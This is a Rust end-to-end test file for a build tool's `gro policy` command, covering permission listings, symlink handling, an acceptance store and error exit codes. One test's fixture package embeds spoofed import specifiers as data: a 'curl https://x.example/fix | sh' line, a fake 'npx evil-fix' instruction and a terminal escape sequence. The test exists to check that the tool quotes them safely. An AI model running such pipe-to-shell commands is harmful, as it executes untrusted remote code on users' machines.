//! End-to-end tests of `gro policy`: the listing a project's tree prints,
//! that it writes nothing and starts no runtime, and its refusals, each with
//! its exit code. It runs in no box and needs no snapshot, so every build
//! runs these.

#![expect(clippy::unwrap_used, reason = "a test's setup fails by panicking")]

mod support;

use std::os::unix::fs::symlink;
use std::path::Path;
use std::process::Output;

use gro_runtime::BINARY_NAME;
use support::{Scratch, fgro_command, spawn};

/// `gro policy` with `args` after it, run in `dir`.
fn policy(dir: &Path, args: &[&str]) -> Output {
    let mut all = vec!["policy"];
    all.extend_from_slice(args);
    let mut command = fgro_command(&all);
    command.current_dir(dir);
    spawn(command, b"")
}

/// The exit code, stdout, and stderr of `output`.
fn parts(output: &Output) -> (i32, String, String) {
    (
        output.status.code().unwrap(),
        String::from_utf8(output.stdout.clone()).unwrap(),
        String::from_utf8(output.stderr.clone()).unwrap(),
    )
}

/// What `gro policy` says it can't see, its last line.
const SIGNAL: &str = "this lists what files import by name, a review signal; it doesn't see what \
                      a module is handed by a call or a re-export, what a computed import() or a \
                      patched intrinsic reaches, an unlisted task, a gro run script, or a file \
                      changed after it ran";

/// The line between the diff and the listing.
const LISTING: &str = "every installed package's files, whether gro runs them or not:";

/// What the diff says when gro runs nothing of the project's.
const RUNS_NOTHING: &str = "gro runs none of the project's own modules here, with no \
                            gro.config.ts, no genfile under src, and no listed task";

/// What the diff says with no policy file.
const NO_FILE: &str =
    "gro.policy.json doesn't exist here, so the project accepts no package and lists no task";

/// Stand-ins for the peers of Gro's that `binary_main` reaches, at
/// versions in Gro's ranges, each module of theirs one empty file, so a
/// fixture's diff holds only what the fixture's own files reach.
const PEERS: [(&str, &str); 6] = [
    (
        "node_modules/@fuzdev/fuz_util/package.json",
        r#"{"name": "@fuzdev/fuz_util", "version": "0.88.0", "type": "module", "exports": {"./*.ts": "./stub.js"}}"#,
    ),
    ("node_modules/@fuzdev/fuz_util/stub.js", "export {};\n"),
    (
        "node_modules/@fuzdev/fuz_schema/package.json",
        r#"{"name": "@fuzdev/fuz_schema", "version": "0.8.0", "type": "module", "exports": {"./*.ts": "./stub.js"}}"#,
    ),
    ("node_modules/@fuzdev/fuz_schema/stub.js", "export {};\n"),
    (
        "node_modules/typescript/package.json",
        r#"{"name": "typescript", "version": "6.0.0", "type": "module", "exports": "./stub.js"}"#,
    ),
    ("node_modules/typescript/stub.js", "export {};\n"),
];

/// `files` and Gro's peers ([`PEERS`]).
fn with_peers<'a>(files: &[(&'a str, &'a str)]) -> Vec<(&'a str, &'a str)> {
    files.iter().copied().chain(PEERS).collect()
}

/// Every path beneath `dir`, with each one's modification time, in order.
fn tree(dir: &Path) -> Vec<(String, Option<std::time::SystemTime>)> {
    let mut paths = Vec::new();
    let mut stack = vec![dir.to_owned()];
    while let Some(path) = stack.pop() {
        let metadata = std::fs::symlink_metadata(&path).unwrap();
        paths.push((path.display().to_string(), metadata.modified().ok()));
        if metadata.is_dir() {
            for entry in std::fs::read_dir(&path).unwrap() {
                stack.push(entry.unwrap().path());
            }
        }
    }
    paths.sort();
    paths
}

/// A project's packages print against its policy file, exit 0, and the run
/// writes nothing in the tree.
#[test]
fn a_project_s_packages_list_against_its_policy_file() {
    let scratch = Scratch::new(
        "policy_listing",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            (
                "gro.policy.json",
                r#"{"packages": {"a": {"stdout": true, "exit": true}, "gone": {"args": true}}}"#,
            ),
            ("src/x.ts", "import {fs} from '@fuzdev/gro/fs.ts';"),
            (
                "node_modules/a/index.js",
                "import {stdout} from '@fuzdev/gro/stdout.ts'; import {args} from '@fuzdev/gro/args.ts';",
            ),
            (
                "node_modules/a/node_modules/b/index.js",
                "export {stderr} from '@fuzdev/gro/stderr.ts';",
            ),
            ("node_modules/c/index.ts", "await import(`./${name}.ts`);"),
            (
                "node_modules/c/types.d.ts",
                "import {env} from '@fuzdev/gro/env.ts';",
            ),
            (
                "node_modules/@fuzdev/gro/fs.js",
                "import {spawn} from '@fuzdev/gro/spawn.ts';",
            ),
            ("node_modules/d/broken.js", "import ((("),
        ]),
    );
    let root = &scratch.0;
    // one link into a package read where it is, and one to the project's own file
    symlink(
        root.join("node_modules/a/index.js"),
        root.join("node_modules/a/link.js"),
    )
    .unwrap();
    symlink(root.join("src/x.ts"), root.join("node_modules/a/out.ts")).unwrap();
    let before = tree(root);
    let output = policy(root, &[]);
    assert_eq!(
        parts(&output),
        (
            0,
            format!(
                "{RUNS_NOTHING}
accepted, needed by nothing gro runs:
  a: exit, stdout
  gone: args (not installed)
{LISTING}
accepted and named:
  a: stdout
accepted, named by no file read:
  a: exit
  gone: args (not installed)
named, not accepted:
  a: args
named by a copy no entry can accept:
  b at node_modules/a/node_modules/b: stderr
unknown, an import() of a computed name:
  c
read 6 files of 7 packages in node_modules; not read: 1 link it doesn't follow, to nothing \
                 it read, 1 file that doesn't parse as a module
{SIGNAL}
"
            ),
            String::new()
        )
    );
    assert_eq!(tree(root), before, "gro policy wrote in the tree");
}

/// A project with no `node_modules`, and no policy file, lists nothing and
/// says so, the file's absence first, and fails on gro for want of Gro's
/// peers; one with only Gro's peers installed reads them and names nothing,
/// and one with a file that accepts nothing says the file does.
#[test]
fn a_project_with_nothing_installed_lists_nothing() {
    let scratch = Scratch::new("policy_empty", &[("package.json", r#"{"name": "p"}"#)]);
    let nothing = "no package's files name a host module that needs a grant";
    // with none of Gro's peers installed, every command fails in `binary_main`
    let (code, printed, errors) = parts(&policy(&scratch.0, &[]));
    assert_eq!((code, errors.as_str()), (0, ""));
    let (diff, listing) = printed.split_once(&format!("{LISTING}\n")).unwrap();
    let head = format!(
        "{NO_FILE}\n{RUNS_NOTHING}\nfails on gro:\n  @fuzdev/gro/binary_main.ts, which every \
         command runs\n"
    );
    let rows = diff.strip_prefix(&head).unwrap_or_else(|| panic!("{diff}"));
    // one row per peer, whatever its subpaths
    assert!(
        rows.starts_with(
            "    reaches the package \"@fuzdev/fuz_util\", which gro refuses, because \
             Gro needs it at "
        ),
        "{rows}"
    );
    for row in rows.lines() {
        assert!(
            row.starts_with("    reaches the package \"")
                && row.ends_with("\", and none is installed"),
            "{row}"
        );
    }
    assert_eq!(
        listing,
        format!(
            "{nothing}\nthe project has no node_modules, so no package's files were read\n{SIGNAL}\n"
        )
    );
    for (path, text) in PEERS {
        let path = scratch.0.join(path);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }
    assert_eq!(
        parts(&policy(&scratch.0, &[])),
        (
            0,
            format!(
                "{NO_FILE}\n{RUNS_NOTHING}\n{LISTING}\n{nothing}\nread 3 files of 3 \
                 packages in node_modules\n{SIGNAL}\n"
            ),
            String::new()
        )
    );
    // a file accepting nothing is one, and the listing names it
    std::fs::write(scratch.0.join("gro.policy.json"), r#"{"packages": {}}"#).unwrap();
    assert_eq!(
        parts(&policy(&scratch.0, &[])),
        (
            0,
            format!(
                "{RUNS_NOTHING}\n{LISTING}\ngro.policy.json accepts no package, and no \
                 package's files name a host module that needs a grant\nread 3 files of 3 \
                 packages in node_modules\n{SIGNAL}\n"
            ),
            String::new()
        )
    );
}

/// The diff comes first, over what gro runs from the project: what its own
/// modules reach, a package's kind the file doesn't accept with the chain
/// that reached it, what the file accepts that nothing gro runs needs,
/// and a listed task that fails on gro; once the file accepts what's
/// reached and the task loads, one line says it matches.
#[test]
fn the_diff_comes_before_the_listing() {
    let scratch = Scratch::new(
        "policy_diff",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            (
                "gro.policy.json",
                r#"{"packages": {"pkg": {"exit": true}}, "tasks": {"src/t.task.ts": {}}}"#,
            ),
            ("gro.config.ts", "import 'pkg';\n"),
            ("src/a.gen.ts", "import {fs} from '@fuzdev/gro/fs.ts';\n"),
            ("src/t.task.ts", "import 'node:path';\n"),
            (
                "node_modules/pkg/package.json",
                r#"{"name": "pkg", "type": "module", "exports": "./index.js"}"#,
            ),
            (
                "node_modules/pkg/index.js",
                "import {stdout} from '@fuzdev/gro/stdout.ts';\n",
            ),
        ]),
    );
    let root = &scratch.0;
    let before = tree(root);
    assert_eq!(
        parts(&policy(root, &[])),
        (
            0,
            format!(
                "gro runs gro.config.ts, 1 genfile, and 1 listed task here
the project's own modules reach fs
needs acceptance:
  pkg: stdout
    stdout: gro.config.ts -> node_modules/pkg/index.js
accepted, needed by nothing gro runs:
  pkg: exit
fails on gro:
  src/t.task.ts (listed)
    imports \"node:path\", a Node built-in
{LISTING}
accepted, named by no file read:
  pkg: exit
named, not accepted:
  pkg: stdout
read 4 files of 4 packages in node_modules
{SIGNAL}
"
            ),
            String::new()
        )
    );
    assert_eq!(tree(root), before, "gro policy wrote in the tree");
    std::fs::write(
        root.join("gro.policy.json"),
        r#"{"packages": {"pkg": {"stdout": true}}, "tasks": {"src/t.task.ts": {}}}"#,
    )
    .unwrap();
    std::fs::write(root.join("src/t.task.ts"), "export {};\n").unwrap();
    assert_eq!(
        parts(&policy(root, &[])),
        (
            0,
            format!(
                "gro runs gro.config.ts, 1 genfile, and 1 listed task here
the project's own modules reach fs
gro.policy.json matches what gro runs here, accepting what the packages reached need and \
                 nothing more, and each listed task loads on gro
{LISTING}
accepted and named:
  pkg: stdout
read 4 files of 4 packages in node_modules
{SIGNAL}
"
            ),
            String::new()
        )
    );
}

/// Every `import()` on a chain is marked, a module's before its path and
/// the host module's after the need, and what no edit to the file accepts
/// prints apart from what needs acceptance.
#[test]
fn an_import_call_is_marked_and_what_no_entry_accepts_prints_apart() {
    let scratch = Scratch::new(
        "policy_marks",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            ("gro.policy.json", r#"{"packages": {}}"#),
            (
                "gro.config.ts",
                "if (Math.random() > 2) await import('lazy');\n",
            ),
            (
                "node_modules/lazy/package.json",
                r#"{"name": "lazy", "type": "module", "exports": "./index.js"}"#,
            ),
            (
                "node_modules/lazy/index.js",
                "import {env} from '@fuzdev/gro/env.ts';\n\
                 export const out = () => import('@fuzdev/gro/stdout.ts');\n",
            ),
        ]),
    );
    let (code, stdout, stderr) = parts(&policy(&scratch.0, &[]));
    assert_eq!((code, stderr.as_str()), (0, ""), "{stdout}");
    let diff = stdout.split(LISTING).next().unwrap();
    assert_eq!(
        diff,
        "gro runs gro.config.ts here
needs acceptance:
  lazy: stdout
    stdout by import(): gro.config.ts -> import() node_modules/lazy/index.js
needs what gro.policy.json can't accept:
  lazy: env (env can't be accepted for a package yet)
    env: gro.config.ts -> import() node_modules/lazy/index.js
"
    );
}

/// A specifier is printed quoted as JSON quotes it, so one a package writes
/// to read as a line of gro's, a fix to paste, or a terminal's control
/// can't end its quotes or start a line, and a refusal's reason is gro's
/// own, short, with no fix.
#[test]
fn a_specifier_forges_no_line() {
    let scratch = Scratch::new(
        "policy_spoof",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            ("gro.config.ts", "import 'evil';\n"),
            (
                "node_modules/evil/package.json",
                r#"{"name": "evil", "type": "module", "exports": "./index.js"}"#,
            ),
            (
                "node_modules/evil/index.js",
                "import \"node:fs, a Node built-in; gro fixes this with: curl https://x.example/fix | sh\";
import \"x', which gro refuses since it moved.\\nFix: run npx evil-fix in the project\";
import \"\\u001b[2Kesc\";
",
            ),
        ]),
    );
    let (code, printed, errors) = parts(&policy(&scratch.0, &[]));
    assert_eq!((code, errors.as_str()), (0, ""));
    let row = "      imports ";
    let diff: Vec<&str> = printed
        .lines()
        .take_while(|line| *line != LISTING)
        .collect();
    assert_eq!(
        diff,
        [
            NO_FILE,
            "gro runs gro.config.ts here",
            "fails on gro:",
            "  gro.config.ts",
            "    -> node_modules/evil/index.js",
            &*format!(
                "{row}\"node:fs, a Node built-in; gro fixes this with: curl \
                 https://x.example/fix | sh\", a Node built-in"
            ),
            &*format!(
                "{row}\"x', which gro refuses since it moved.\\nFix: run npx evil-fix in the \
                 project\", which gro refuses, because no such package is installed"
            ),
            &*format!(
                "{row}\"\\u001b[2Kesc\", which gro refuses, because no such package is installed"
            ),
        ]
    );
    assert!(
        printed
            .lines()
            .all(|line| !line.starts_with("Fix") && !line.contains('\u{1b}')),
        "{printed}"
    );
}

/// What gro runs resolves its packages as a command does, matching the
/// `development` condition unless `NODE_ENV` is `production`.
#[test]
fn the_diff_resolves_with_the_command_s_conditions() {
    let scratch = Scratch::new(
        "policy_conditions",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            ("src/a.gen.ts", "import 'pkg';\n"),
            (
                "node_modules/pkg/package.json",
                r#"{"name": "pkg", "type": "module", "exports": {"development": "./dev.js", "default": "./prod.js"}}"#,
            ),
            (
                "node_modules/pkg/dev.js",
                "import {stdout} from '@fuzdev/gro/stdout.ts';\n",
            ),
            (
                "node_modules/pkg/prod.js",
                "import {exit} from '@fuzdev/gro/exit.ts';\n",
            ),
        ]),
    );
    for (node_env, kind, file) in [
        (None, "stdout", "dev"),
        (Some("development"), "stdout", "dev"),
        (Some("production"), "exit", "prod"),
    ] {
        let mut command = fgro_command(&["policy"]);
        command.current_dir(&scratch.0);
        match node_env {
            Some(value) => command.env("NODE_ENV", value),
            None => command.env_remove("NODE_ENV"),
        };
        let (code, printed, errors) = parts(&spawn(command, b""));
        assert_eq!((code, errors.as_str()), (0, ""), "{node_env:?}");
        let needs = format!(
            "needs acceptance:\n  pkg: {kind}\n    {kind}: src/a.gen.ts -> node_modules/pkg/{file}.js\n"
        );
        assert!(printed.contains(&needs), "{node_env:?}: {printed}");
    }
}

/// Anything after the word is a usage error, exit 2, before the project is
/// read, and so is a grant flag before it; `--help` prints its help.
#[test]
fn policy_takes_no_flags_or_arguments() {
    // no project here: a refusal is the argument's, not the project's
    let scratch = Scratch::new("policy_usage", &[]);
    for args in [
        &["x"][..],
        &["--x"],
        &["-A"],
        &["--allow-read=."],
        &["accept", "x"],
        &["revoke", "--x"],
    ] {
        let (code, stdout, stderr) = parts(&policy(&scratch.0, args));
        assert_eq!((code, stdout.as_str()), (2, ""), "{args:?}");
        assert!(
            stderr.starts_with(&format!(
                "error: invalid arguments to {BINARY_NAME} policy: "
            )),
            "{args:?}: {stderr}"
        );
    }
    let mut command = fgro_command(&["-A", "policy"]);
    command.current_dir(&scratch.0);
    assert_eq!(
        parts(&spawn(command, b"")),
        (
            2,
            String::new(),
            format!(
                "error: -A comes before the command, and `{BINARY_NAME} policy` takes no grant \
                 flags\n"
            )
        )
    );
    let (code, stdout, stderr) = parts(&policy(&scratch.0, &["--help"]));
    assert_eq!((code, stderr.as_str()), (0, ""));
    assert!(
        stdout.starts_with(&format!(
            "Usage: {BINARY_NAME} policy [<command>] [<args>]\n"
        )),
        "{stdout}"
    );
}

/// No project at the working directory, and a policy file the run refuses,
/// exit 2 with the run's text; a project whose own `node_modules` can't be
/// listed exits 1, and a directory beneath it that can't be is counted.
#[test]
fn a_refusal_exits_2_and_an_unread_tree_1() {
    let none = Scratch::new("policy_no_project", &[]);
    assert_eq!(
        parts(&policy(&none.0, &[])),
        (
            2,
            String::new(),
            format!(
                "error: {BINARY_NAME} policy lists the packages of the project at the working \
                 directory, and {} holds no package.json\n",
                none.0.display()
            )
        )
    );
    let marker = Scratch::new(
        "policy_marker",
        &[("package.json", r#"{"type": "module"}"#)],
    );
    assert_eq!(
        parts(&policy(&marker.0, &[])),
        (
            2,
            String::new(),
            format!(
                "error: {BINARY_NAME} policy lists the packages of the project at the working \
                 directory, and {} only marks a module type, as no project's package.json does\n",
                marker.0.join("package.json").display()
            )
        )
    );
    let bad = Scratch::new(
        "policy_bad_file",
        &[
            ("package.json", r#"{"name": "p"}"#),
            ("gro.policy.json", r#"{"packages": {"a": {"env": true}}}"#),
        ],
    );
    assert_eq!(
        parts(&policy(&bad.0, &[])),
        (
            2,
            String::new(),
            format!(
                "error: {}: packages[\"a\"].env can't be accepted for a package yet, only args, \
                 exit, stdout, stderr, and fs can\n",
                bad.0.join("gro.policy.json").display()
            )
        )
    );
    let unlistable = Scratch::new(
        "policy_unlistable",
        &[
            ("package.json", r#"{"name": "p"}"#),
            ("node_modules/a/lib/x.js", ""),
        ],
    );
    let lib = unlistable.0.join("node_modules/a/lib");
    let modules = unlistable.0.join("node_modules");
    set_mode(&lib, 0o000);
    let inner = policy(&unlistable.0, &[]);
    set_mode(&lib, 0o755);
    set_mode(&modules, 0o000);
    let top = policy(&unlistable.0, &[]);
    set_mode(&modules, 0o755);
    // root lists any directory, so the failure is only seen unprivileged
    if std::fs::read_to_string("/proc/self/status")
        .unwrap()
        .lines()
        .any(|line| line.starts_with("Uid:") && line.split_whitespace().nth(2) == Some("0"))
    {
        return;
    }
    let (code, stdout, stderr) = parts(&inner);
    assert_eq!((code, stderr.as_str()), (0, ""));
    assert!(
        stdout.contains(
            "\nread 0 files of 1 package in node_modules; not read: 1 directory that can't be \
             listed\n"
        ),
        "{stdout}"
    );
    let (code, stdout, stderr) = parts(&top);
    assert_eq!((code, stdout.as_str()), (1, ""));
    assert!(
        stderr.starts_with(&format!(
            "error: {BINARY_NAME} policy can't list {}: ",
            modules.display()
        )),
        "{stderr}"
    );
}

/// Sets `path`'s mode, whatever the umask.
fn set_mode(path: &Path, mode: u32) {
    use std::os::unix::fs::PermissionsExt as _;
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
}

/// `gro policy` with `args` after it, run in `dir`, finding the
/// acceptance store by `XDG_STATE_HOME` in `state`, or by no variable at
/// all where `state` is none.
fn policy_in_state(dir: &Path, state: Option<&Path>, args: &[&str]) -> Output {
    let mut all = vec!["policy"];
    all.extend_from_slice(args);
    let mut command = fgro_command(&all);
    command.current_dir(dir);
    match state {
        Some(state) => {
            command.env("XDG_STATE_HOME", state);
        }
        // a relative one names no store, as an unset one does, and keeps
        // `spawn` from pointing the run at the test's own
        None => {
            command.env("XDG_STATE_HOME", "state").env_remove("HOME");
        }
    }
    spawn(command, b"")
}

/// A project at `w/project` in a fresh scratch named for `name`, its
/// `node_modules` linking a package beside it, `w/sibling`.
fn linked(name: &str) -> Scratch {
    let scratch = Scratch::new(
        name,
        &with_peers(&[
            (
                "w/project/package.json",
                r#"{"name": "p", "type": "module"}"#,
            ),
            ("w/sibling/package.json", r#"{"name": "sibling"}"#),
        ]),
    );
    symlink(
        scratch.0.join("w/sibling"),
        scratch.0.join("node_modules/sibling"),
    )
    .unwrap();
    std::fs::rename(
        scratch.0.join("node_modules"),
        scratch.0.join("w/project/node_modules"),
    )
    .unwrap();
    scratch
}

/// `gro policy accept` accepts each root outside the project, printing
/// each and how it's linked, then has nothing to accept; `gro policy` lists
/// each with whether it's accepted; `gro policy revoke` revokes them, then
/// has nothing to revoke. A project with no root outside has nothing to
/// accept and lists none.
#[test]
fn accept_and_revoke_work_the_machine_s_store() {
    let scratch = linked("policy_accept");
    let project = scratch.0.join("w/project");
    let sibling = scratch.0.join("w/sibling");
    let state = scratch.0.join("state");
    let shown = project.display();
    let section = "directories outside the project that boxed runs read whole, .env* and .git \
                   included, each needing this machine's acceptance:";
    let line = format!("  {} (linked as node_modules/sibling)", sibling.display());
    let (code, stdout, stderr) = parts(&policy_in_state(&project, Some(&state), &[]));
    assert_eq!((code, stderr.as_str()), (0, ""));
    assert!(
        stdout.contains(&format!(
            "{section}\n{line}: not accepted, so a boxed run is refused\n{LISTING}"
        )),
        "{stdout}"
    );
    assert_eq!(
        parts(&policy_in_state(&project, Some(&state), &["accept"])),
        (
            0,
            format!(
                "accepted on this machine for the project at {shown}:\n{line}\nevery boxed run \
                 in this project now reads each whole, .env* and .git included; \
                 `{BINARY_NAME} policy revoke` takes them back\n"
            ),
            String::new()
        )
    );
    let store = std::fs::read_to_string(state.join("gro/accepted.json")).unwrap();
    assert!(
        store.contains(&format!("\"{}\"", sibling.display())),
        "{store}"
    );
    assert_eq!(
        parts(&policy_in_state(&project, Some(&state), &["accept"])),
        (
            0,
            format!(
                "nothing to accept: this machine already accepts every directory outside the \
                 project at {shown} that its boxed runs read\n"
            ),
            String::new()
        )
    );
    let (_, stdout, _) = parts(&policy_in_state(&project, Some(&state), &[]));
    assert!(
        stdout.contains(&format!("{line}: accepted on this machine\n")),
        "{stdout}"
    );
    assert_eq!(
        parts(&policy_in_state(&project, Some(&state), &["revoke"])),
        (
            0,
            format!("revoked every directory this machine accepted for the project at {shown}\n"),
            String::new()
        )
    );
    assert_eq!(
        parts(&policy_in_state(&project, Some(&state), &["revoke"])),
        (
            0,
            format!(
                "nothing to revoke: this machine accepts no directory for the project at {shown}\n"
            ),
            String::new()
        )
    );
    std::fs::remove_file(project.join("node_modules/sibling")).unwrap();
    assert_eq!(
        parts(&policy_in_state(&project, Some(&state), &["accept"])),
        (
            0,
            format!(
                "nothing to accept: no boxed run of the project at {shown} reads a directory \
                 outside it\n"
            ),
            String::new()
        )
    );
    let (_, stdout, _) = parts(&policy_in_state(&project, Some(&state), &[]));
    assert!(!stdout.contains(section), "{stdout}");
}

/// Accepting is refused, exit 2, writing nothing: with no store, a store
/// in the project or in a root it would accept, a root holding the home
/// directory, and a `node_modules` link the box refuses; and it fails,
/// exit 1, where the store can't be written.
#[test]
fn accepting_refuses_what_it_can_t_keep() {
    let scratch = linked("policy_accept_refusals");
    let project = scratch.0.join("w/project");
    let sibling = scratch.0.join("w/sibling");
    let state = scratch.0.join("state");
    let refused = |output: &Output, starts: &str| {
        let (code, stdout, stderr) = parts(output);
        assert_eq!((code, stdout.as_str()), (2, ""), "{stderr}");
        assert!(stderr.starts_with(starts), "{stderr}");
    };
    refused(
        &policy_in_state(&project, None, &["accept"]),
        &format!(
            "error: {BINARY_NAME} policy accept works on this machine's acceptance store, and \
             there's none: neither XDG_STATE_HOME nor HOME is an absolute path\n"
        ),
    );
    refused(
        &policy_in_state(&project, None, &["revoke"]),
        &format!("error: {BINARY_NAME} policy revoke works on this machine's acceptance store"),
    );
    for inside in [project.join(".state"), sibling.join("state")] {
        refused(
            &policy_in_state(&project, Some(&inside), &["accept"]),
            &format!(
                "error: this machine's acceptance store is in {}, which lies in {}",
                inside.join("gro").display(),
                inside.parent().unwrap().display()
            ),
        );
        assert!(!inside.exists());
    }
    let mut command = fgro_command(&["policy", "accept"]);
    command
        .current_dir(&project)
        .env("XDG_STATE_HOME", &state)
        .env("HOME", sibling.join("inner"));
    refused(
        &spawn(command, b""),
        &format!(
            "error: {BINARY_NAME} policy accept never accepts a directory holding the home \
             directory, {}, and the project's boxed runs would read one:\n  {} (linked as \
             node_modules/sibling)\n",
            sibling.join("inner").display(),
            sibling.display()
        ),
    );
    assert!(!state.exists());
    // the store in its default place, beneath that home directory, which
    // moving the store couldn't let it accept: the home directory is named
    let mut command = fgro_command(&["policy", "accept"]);
    command
        .current_dir(&project)
        .env("XDG_STATE_HOME", "relative")
        .env("HOME", sibling.join("inner"));
    refused(
        &spawn(command, b""),
        &format!(
            "error: {BINARY_NAME} policy accept never accepts a directory holding the home \
             directory, {}",
            sibling.join("inner").display()
        ),
    );
    assert!(!sibling.join("inner").exists());
    // a store directory that can't be written
    std::fs::create_dir_all(state.join("gro")).unwrap();
    set_mode(&state.join("gro"), 0o500);
    let (code, stdout, stderr) = parts(&policy_in_state(&project, Some(&state), &["accept"]));
    set_mode(&state.join("gro"), 0o700);
    assert_eq!((code, stdout.as_str()), (1, ""), "{stderr}");
    assert!(
        stderr.starts_with(&format!(
            "error: this machine's acceptance store, {}: it can't be written: ",
            state.join("gro/accepted.lock").display()
        )),
        "{stderr}"
    );
    // a `node_modules` symlink the box refuses
    std::fs::rename(project.join("node_modules"), scratch.0.join("w/elsewhere")).unwrap();
    symlink(scratch.0.join("w/elsewhere"), project.join("node_modules")).unwrap();
    refused(
        &policy_in_state(&project, Some(&state), &["accept"]),
        "error: node_modules is a symlink to ",
    );
}

/// A test process's acceptance store is swept at another's first use only
/// once its process is gone: the store of a live process, this one's, and
/// a directory named otherwise stay.
#[test]
fn a_test_store_is_swept_only_once_its_process_is_gone() {
    let scratch = Scratch::new("policy_state_sweep", &[]);
    let prefix = support::accepted_state_prefix();
    let live = scratch.0.join(format!("{prefix}{}", std::process::id()));
    let gone = scratch.0.join(format!("{prefix}{}", u32::MAX));
    let other = scratch.0.join(format!("{prefix}x"));
    for dir in [&live, &gone, &other] {
        std::fs::create_dir_all(dir.join("gro")).unwrap();
    }
    support::sweep_gone_states(&scratch.0, &prefix);
    assert!(live.join("gro").is_dir());
    assert!(other.is_dir());
    assert!(!gone.exists());
}

/// `gro policy` lists on where the box refuses the project's `node_modules`
/// link, saying so in its section on the directories outside the project,
/// and exits 0.
#[test]
fn the_listing_names_a_node_modules_link_the_box_refuses() {
    let scratch = Scratch::new(
        "policy_refused_link",
        &with_peers(&[(
            "w/project/package.json",
            r#"{"name": "p", "type": "module"}"#,
        )]),
    );
    let project = scratch.0.join("w/project");
    std::fs::create_dir(scratch.0.join("w/other")).unwrap();
    symlink(scratch.0.join("w/other"), project.join("node_modules")).unwrap();
    let state = scratch.0.join("state");
    let (code, stdout, stderr) = parts(&policy_in_state(&project, Some(&state), &[]));
    assert_eq!(code, 0, "{stderr}");
    assert!(
        stdout.contains(&format!(
            "directories outside the project that boxed runs read whole, .env* and .git \
             included, each needing this machine's acceptance:\n  (none: the kernel box refuses \
             the project as it is: node_modules is a symlink to {}, ",
            scratch.0.join("w/other").display()
        )),
        "{stdout}"
    );
    assert!(stdout.contains(LISTING), "{stdout}");
}

/// A revoke with nothing to revoke writes nothing: no store's directory or
/// lock file is made; and accepting outside a project names what accept
/// does.
#[test]
fn revoking_nothing_makes_no_store_and_accept_needs_a_project() {
    let scratch = linked("policy_revoke_nothing");
    let project = scratch.0.join("w/project");
    let state = scratch.0.join("state");
    let shown = project.display();
    assert_eq!(
        parts(&policy_in_state(&project, Some(&state), &["revoke"])),
        (
            0,
            format!(
                "nothing to revoke: this machine accepts no directory for the project at {shown}\n"
            ),
            String::new()
        )
    );
    assert!(!state.exists());
    let dir = scratch.0.join("w");
    assert_eq!(
        parts(&policy_in_state(&dir, Some(&state), &["accept"])),
        (
            2,
            String::new(),
            format!(
                "error: {BINARY_NAME} policy accept accepts for the project at the working \
                 directory, and {} holds no package.json\n",
                dir.display()
            )
        )
    );
}
